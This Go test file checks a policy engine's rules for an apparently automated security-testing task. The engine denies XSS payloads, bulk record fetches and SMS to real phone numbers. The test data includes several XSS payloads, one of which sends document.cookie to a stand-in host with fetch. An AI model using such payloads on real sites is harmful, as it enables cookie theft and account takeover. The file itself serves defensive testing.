package policy

// 规范第六章：分类型行为边界的用例（见 type_rules.go）。

import (
	"context"
	"net/url"
	"testing"
)

func mustQuery(t *testing.T, raw string) url.Values {
	t.Helper()
	q, err := url.ParseQuery(raw)
	if err != nil {
		t.Fatal(err)
	}
	return q
}

func TestTypeRulesXSSPayloadDenied(t *testing.T) {
	e := newTestEngine(t, testEngagement(t))
	ctx := context.Background()
	for name, body := range map[string]string{
		"alert 弹窗":           `<script>alert(document.domain)</script>`,
		"prompt 弹窗":          `x"><img src=x onerror=prompt(1)>`,
		"confirm 弹窗":         `<svg onload=confirm(1)>`,
		"外带 document.cookie": `<script>fetch("https://oob.example/?"+document.cookie)</script>`,
	} {
		d := e.DecideRequest(ctx, "task-xss", Request{
			Method: "POST", Host: "app.example.com", Path: "/profile",
			Body: []byte(body),
		})
		if d.Action != ActionDeny || d.Rule != "R6_xss_payload" {
			t.Fatalf("%s: 应命中 R6_xss_payload，得到 %s/%s %s", name, d.Action, d.Rule, d.Reason)
		}
	}
	// 对照：console.log 是规范允许的验证写法，必须放行。
	d := e.DecideRequest(ctx, "task-xss", Request{
		Method: "POST", Host: "app.example.com", Path: "/profile",
		Body: []byte(`<script>console.log(document.domain)</script>`),
	})
	if d.Action == ActionDeny && d.Rule == "R6_xss_payload" {
		t.Fatalf("console.log 验证不应被 XSS 规则拦: %s", d.Reason)
	}
}

func TestTypeRulesBulkFetchDenied(t *testing.T) {
	e := newTestEngine(t, testEngagement(t))
	ctx := context.Background()
	cases := []struct{ name, query string }{
		{"limit 过大", "limit=5000"},
		{"pageSize 过大", "pageSize=200"},
		{"翻页过深", "page=100"},
		{"offset 过大", "offset=50000"},
	}
	for _, c := range cases {
		d := e.DecideRequest(ctx, "task-bulk", Request{
			Method: "GET", Host: "app.example.com", Path: "/api/users",
			Query: mustQuery(t, c.query),
		})
		if d.Action != ActionDeny || d.Rule != "R6_bulk_fetch" {
			t.Fatalf("%s: 应命中 R6_bulk_fetch，得到 %s/%s %s", c.name, d.Action, d.Rule, d.Reason)
		}
	}
	// 对照：取 1~3 条取样必须放行。
	d := e.DecideRequest(ctx, "task-bulk", Request{
		Method: "GET", Host: "app.example.com", Path: "/api/users",
		Query: mustQuery(t, "limit=3&page=1"),
	})
	if d.Action != ActionAllow {
		t.Fatalf("取样 3 条应放行，得到 %s/%s %s", d.Action, d.Rule, d.Reason)
	}
}

func TestTypeRulesRealContactDenied(t *testing.T) {
	e := newTestEngine(t, testEngagement(t))
	ctx := context.Background()

	// 真实号码（不在测试账号绑定清单里）→ 拒。
	d := e.DecideRequest(ctx, "task-sms", Request{
		Method: "POST", Host: "app.example.com", Path: "/api/sms/send",
		Query: mustQuery(t, "phone=13912345678"),
	})
	if d.Action != ActionDeny || d.Rule != "R6_contact_real_target" {
		t.Fatalf("真实号码应命中 R6_contact_real_target，得到 %s/%s %s", d.Action, d.Rule, d.Reason)
	}
	// JSON body 里的手机号同样拦。
	d = e.DecideRequest(ctx, "task-sms", Request{
		Method: "POST", Host: "app.example.com", Path: "/api/sms/send",
		Body: []byte(`{"mobile":"13912345678","code":"1234"}`),
	})
	if d.Action != ActionDeny || d.Rule != "R6_contact_real_target" {
		t.Fatalf("JSON body 真实号码应被拦，得到 %s/%s %s", d.Action, d.Rule, d.Reason)
	}
	// 测试账号绑定号码（+8613800000000）→ 不因 6.6 被拒（是否放行由其余规则决定）。
	d = e.DecideRequest(ctx, "task-sms", Request{
		Method: "POST", Host: "app.example.com", Path: "/api/sms/send",
		Query: mustQuery(t, "phone=%2B8613800000000"),
	})
	if d.Rule == "R6_contact_real_target" {
		t.Fatalf("测试账号绑定号码不应命中 6.6 拒绝: %s", d.Reason)
	}
}
